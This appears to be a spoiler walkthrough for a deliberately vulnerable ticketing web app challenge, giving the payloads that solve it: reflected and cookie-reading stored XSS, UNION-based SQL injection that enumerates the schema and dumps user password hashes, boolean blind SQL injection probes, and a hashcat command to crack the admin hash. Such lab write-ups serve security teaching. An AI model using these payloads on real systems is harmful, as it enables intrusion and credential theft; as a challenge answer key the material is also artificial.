# Walkthrough / solution

Spoilers below — stop here if you want to solve the challenge yourself first.
The goal stated on the login page: find all four bugs, use the SQLi to
recover the admin password hash, then crack it offline.

Log in as `user` / `password123` first (shown on the login page too).

## 1. Reflected XSS — `search.php`

Go to **Search** and submit:
```
<script>alert(1)</script>
```
The alert fires immediately — the query string is echoed into the page with
no encoding. See `reports/reflected-xss.md` for the code and fix.

## 2. Stored XSS — inside a ticket

Open any ticket and reply with:
```
<img src=x onerror=alert(document.cookie)>
```
It fires now, and again every time anyone re-opens that ticket, because it's
saved in the `replies` table, not just reflected in the URL. See
`reports/stored-xss.md`.

## 3. In-band SQLi (UNION) — `index.php?status=`

### 3a. Confirm it's injectable
```
index.php?status=xyz'
```
→ a raw database error, proving the value lands inside the SQL string.

### 3b. Find the column count
```
index.php?status=open' ORDER BY 1-- -
index.php?status=open' ORDER BY 2-- -
index.php?status=open' ORDER BY 3-- -
index.php?status=open' ORDER BY 4-- -
```
Errors out at 4 → the query selects 3 columns.

### 3c. Find which column renders on screen
```
index.php?status=xyz' UNION SELECT 1,2,3-- -
```
`2` shows up where the ticket title normally appears — so column 2 is the
one worth putting real data in.

### 3d. Enumerate the schema (don't assume table/column names)
```
index.php?status=xyz' UNION SELECT 1,table_name,3 FROM information_schema.tables WHERE table_schema=database()-- -
```
lists every table (`users`, `tickets`, `replies`). Then:
```
index.php?status=xyz' UNION SELECT 1,column_name,3 FROM information_schema.columns WHERE table_name='users'-- -
```
lists `id, username, password, role`.

### 3e. Pull the admin's hash
```
index.php?status=' UNION SELECT id,username,password FROM users-- -
```
The admin row's 64-character SHA-256 hash appears in the ticket list.
Full detail in `reports/inband-sqli.md`.

## 4. Blind SQLi (boolean) — `check.php` (the "Ticket check" form)

Even with zero visible data, true/false alone can leak anything:
```
check.php?id=1 AND 1=1      -> Ticket exists.
check.php?id=1 AND 1=2      -> Ticket not found.
check.php?id=1 AND (SELECT username FROM users WHERE id=1)='admin'  -> confirms the guess
```
Run `scripts/blind_extract.py` to automate pulling the admin hash one
character at a time with a binary search — useful if `index.php` weren't
available and this were the only injectable page. Details in
`reports/blind-sqli.md`.

## 5. Crack the hash

The leaked value is `SHA2(password, 256)`. With the hash saved to
`hash.txt`:
```
hashcat -m 1400 -a 0 hash.txt wordlist.txt
```
`wordlist.txt` in this repo includes the right password, so this resolves
quickly — the point is demonstrating the SQLi → hash → plaintext chain, not
a serious brute force.

## 6. Log in as admin

Use the recovered password on `login.php`. Any page now shows the
congratulations banner — that's the finish line.
